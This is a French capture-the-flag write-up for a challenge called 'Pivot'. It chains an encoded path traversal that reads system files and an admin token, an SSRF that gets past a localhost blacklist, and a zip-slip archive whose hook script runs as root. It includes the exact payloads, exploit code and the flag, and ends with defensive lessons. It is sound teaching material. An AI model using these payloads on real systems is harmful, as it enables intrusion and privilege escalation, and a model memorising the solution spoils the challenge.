# Pivot — Misc (id 98)

## Énoncé

> You said you can hack into any system, right?  
> Prove it.
>
> **Author:** t4k1

Catégorie `misc`, type `docker`, tags fournis par la plateforme : `zip-slip`, `path-traversal`, `ssrf`.

Le service est un petit menu texte accessible en TLS :

```text
+-------------+
|  P I V O T  |
+-------------+

commands:
  read <path>    read a file from files/
  fetch <url>    fetch a url
  exit
```

## 1. Path traversal dans `read`

On devine très vite un premier filtre en testant :

```text
> read /etc/passwd
[-] absolute paths are not allowed
> read ../etc/passwd
[*] reading files/etc/passwd
[-] not found
```

`../` a été supprimé. Mais en lisant le code source de l'application via une variante encodée, on comprend l'ordre des opérations.

### Contournement du filtre

Le code fait :

```python
path = unquote(path.replace("../", ""))
with open("/opt/app/files/" + path, "rb") as f:
    ...
```

Le `replace("../", "")` est appliqué **avant** `unquote()`. Il suffit donc d'envoyer les `../` encodés en `%2e%2e%2f` ou plus simplement `..%2f` :

```text
> read ..%2f..%2f..%2fetc%2fpasswd
[*] reading files/../../../etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
app:x:1002:1002::/opt/app:/usr/sbin/nologin
```

Comme le répertoire de travail est `/opt/app` et que le préfixe est `/opt/app/files/`, trois remontées (`../../../`) ramènent à la racine `/`.

### Lire le code de l'application

On lit `/proc/self/cmdline` pour connaître le script lancé :

```text
> read ..%2f..%2f..%2fproc%2fself%2fcmdline
[*] reading files/../../../proc/self/cmdline
python3 /opt/app/app.py
```

Puis `/opt/app/app.py` :

```python
BASE = "/opt/app/files/"
...
def do_read(path):
    if path.startswith("/"):
        say("[-] absolute paths are not allowed")
        return
    path = unquote(path.replace("../", ""))
    ...
```

Le même fichier montre aussi `do_fetch()` :

```python
host = urlsplit(url).hostname or ""
if host in ("localhost", "127.0.0.1"):
    say("[-] blocked: no localhost allowed")
    return
p = subprocess.run(["curl", "-sSi", "--max-time", "2",
                    "--proto", "=http,gopher", "--url", url], ...)
```

Le SSRF est donc protégé par une simple liste noire de deux chaînes exactes.

## 2. Découverte de l'administration locale

On lit `/entrypoint.sh` (lisible par tous) :

```text
> read ..%2f..%2f..%2fentrypoint.sh
```

Le script de démarrage révèle toute l'architecture :

```sh
TOKEN=$(od -An -N16 -tx1 /dev/urandom | tr -d ' \n')
PORT=$((8000 + $(od -An -N2 -tu2 /dev/urandom | tr -d ' ') % 1000))

mkdir -p /var/lib/backup/inbox
chmod 1733 /var/lib/backup/inbox
...
cat > /home/sysadmin/.bash_history <<HIST
ls
cd /opt/admin
export ADMIN_TOKEN=$TOKEN
uvicorn admin:app --host 127.0.0.1 --port \$((8000 + RANDOM % 1000)) &
...
HIST
chmod 644 /home/sysadmin/.bash_history
...
env -i PATH=/usr/bin:/bin HOME=/home/sysadmin ADMIN_TOKEN=$TOKEN \
    setpriv --reuid=sysadmin --regid=sysadmin --init-groups \
    python3 -m uvicorn admin:app --app-dir /opt/admin --host 127.0.0.1 --port $PORT --log-level critical &
(while true; do python3 /opt/backup/restore.py || true; sleep 15; done) &
```

Trois informations cruciales :

1. l'admin panel écoute uniquement sur `127.0.0.1` sur un port aléatoire entre 8000 et 8999, en tant que `sysadmin` (uid 1001) ;
2. son token est écrit dans `/home/sysadmin/.bash_history`, lisible par tous (`chmod 644`) ;
3. une boucle **root** exécute `/opt/backup/restore.py` toutes les 15 secondes.

On lit l'historique :

```text
> read ..%2f..%2f..%2fhome%2fsysadmin%2f.bash_history
...
export ADMIN_TOKEN=...
```

Et on trouve le port d'écoute dans `/proc/net/tcp` :

```text
> read ..%2f..%2f..%2fproc%2fnet%2ftcp
...
1: 0100007F:2028 00000000:0000 0A ... uid 1001
```

`0100007F` = `127.0.0.1` (little-endian) et `2028` en hexadécimal = `8232` en décimal. (Le port change à chaque instance ; dans une autre instance on a par exemple obtenu `0x1f4a` = 8010.)

On pouvait aussi lire `/proc/<pid>/cmdline` pour voir `--port 8232`.

## 3. SSRF : contourner la liste noire `localhost` / `127.0.0.1`

Le filtre compare exactement le hostname à `localhost` ou `127.0.0.1`. Or `curl` accepte de nombreuses écritures de l'adresse loopback :

- `127.1` (forme courte de `127.0.0.1`)
- `0x7f000001`
- `2130706433` (entier décimal)

```text
> fetch http://127.1:8232/
[*] fetching http://127.1:8232/
HTTP/1.1 200 OK
server: uvicorn
content-type: application/json

{"service":"admin panel"}
```

Aucune des trois variantes ne correspond aux chaînes bloquées, et pourtant toutes pointent vers `127.0.0.1`.

On récupère alors la spécification OpenAPI :

```text
> fetch http://127.1:8232/openapi.json
```

L'admin panel est une application FastAPI avec :

- `GET /` → `{"service":"admin panel"}`
- `GET /health`
- `GET /upload?token=<ADMIN_TOKEN>&name=<nom>&data=<base64>`

Le paramètre `token` est obligatoire et `data` doit être du base64 :

```text
> fetch http://127.1:8232/upload?token=wrong&name=x&data=aGVsbG8=
HTTP/1.1 403 Forbidden
{"detail":"bad token"}

> fetch http://127.1:8232/upload?token=<ADMIN_TOKEN>&name=x&data=aGVsbG8=
HTTP/1.1 400 Bad Request
{"detail":"data must be base64"}
```

## 4. Zip-slip et hook exécuté en root

On lit `/opt/backup/restore.py` via le path traversal :

```python
INBOX = "/var/lib/backup/inbox"
RESTORE = "/var/lib/backup/restore"
HOOKS = "/var/lib/backup/hooks"

for name in sorted(os.listdir(INBOX)):
    path = os.path.join(INBOX, name)
    try:
        with zipfile.ZipFile(path) as z:
            for entry in z.namelist():
                if entry.endswith("/"):
                    continue
                dest = os.path.join(RESTORE, entry)
                os.makedirs(os.path.dirname(dest), exist_ok=True)
                with open(dest, "wb") as f:
                    f.write(z.read(entry))
    except (zipfile.BadZipFile, OSError):
        pass
    os.remove(path)

for hook in sorted(os.listdir(HOOKS)):
    path = os.path.join(HOOKS, hook)
    if hook.endswith(".sh"):
        subprocess.run(["sh", path], ...)
```

Deux vulnérabilités s'enchaînent :

1. **Zip-slip** : `os.path.join(RESTORE, entry)` n'est pas normalisé. Une entrée ZIP nommée `../hooks/pwn.sh` est extraite vers `/var/lib/backup/restore/../hooks/pwn.sh`, c'est-à-dire `/var/lib/backup/hooks/pwn.sh`.
2. **Exécution en root** : juste après l'extraction, `restore.py` exécute tous les fichiers `.sh` présents dans `/var/lib/backup/hooks`.

On fabrique donc un ZIP contenant un script qui copie le flag root vers un fichier lisible par l'utilisateur `app` :

```python
hook = """#!/bin/sh
cp /root/flag.txt /opt/app/files/agent_g_flag.txt 2>/dev/null
chmod 644 /opt/app/files/agent_g_flag.txt 2>/dev/null
"""

zbuf = io.BytesIO()
with zipfile.ZipFile(zbuf, "w") as z:
    z.writestr("../hooks/agent_g_pwn.sh", hook)
zip_b64 = base64.b64encode(zbuf.getvalue()).decode()
```

On envoie l'archive via l'admin panel (en passant par la SSRF `fetch`) :

```python
params = urllib.parse.urlencode({
    "token": ADMIN_TOKEN,
    "name": "agent_g.zip",
    "data": zip_b64,
})
c.cmd("fetch http://127.1:%d/upload?%s" % (admin_port, params))
```

L'admin panel répond :

```json
{"saved":"agent_g.zip","note":"restored on the next backup run"}
```

Il ne reste qu'à attendre au maximum 15 secondes (le temps que la boucle root exécute `restore.py`), puis à relire le fichier copié :

```text
> read ..%2f..%2f..%2fopt%2fapp%2ffiles%2fagent_g_flag.txt

== /root/flag.txt
shellmates{r34d_f3tch_p1v0t_z1p_sl1p_r00t}
```

Le script complet et testé est dans `challenges/misc/pivot/solve.py` :

```bash
python3 challenges/misc/pivot/solve.py <host_de_l_instance>
```

Il retrouve automatiquement le token admin, le port de l'admin panel, construit le ZIP zip-slip, l'envoie par SSRF et relit le flag.

## Flag

```text
shellmates{r34d_f3tch_p1v0t_z1p_sl1p_r00t}
```

## Pourquoi ça marche / leçons

- **Ordre des sanitizers** : remplacer `../` puis décoder l'URL revient à ne rien filtrer. Il faut toujours décoder/normaliser avant de valider, puis vérifier que le chemin résolu reste dans le répertoire autorisé (`os.path.realpath`).
- **Liste noire incomplète** : bloquer `localhost` et `127.0.0.1` ne bloque pas `127.1`, `0x7f000001`, `[::1]`, ni les redirections. La bonne défense est de résoudre le hostname et de vérifier que l'IP n'est pas privée/loopback.
- **Zip-slip** : ne jamais faire confiance aux noms d'entrées d'une archive ; vérifier que `os.path.realpath(dest)` commence bien par le répertoire de destination.
- **Défense en profondeur** : ici le service d'extraction tourne en root et exécute des hooks arbitraires dans le même dossier que celui que le zip-slip peut atteindre. Même si un seul maillon casse, la chaîne complète tombe.
- **Erreur de débutant** : avoir testé `read ../etc/passwd` et conclu que le path traversal était bloqué, sans penser à l'encodage URL appliqué après le filtre. De même, ne pas oublier que les ports internes changent à chaque instance : il faut les relire dans `/proc/net/tcp`.
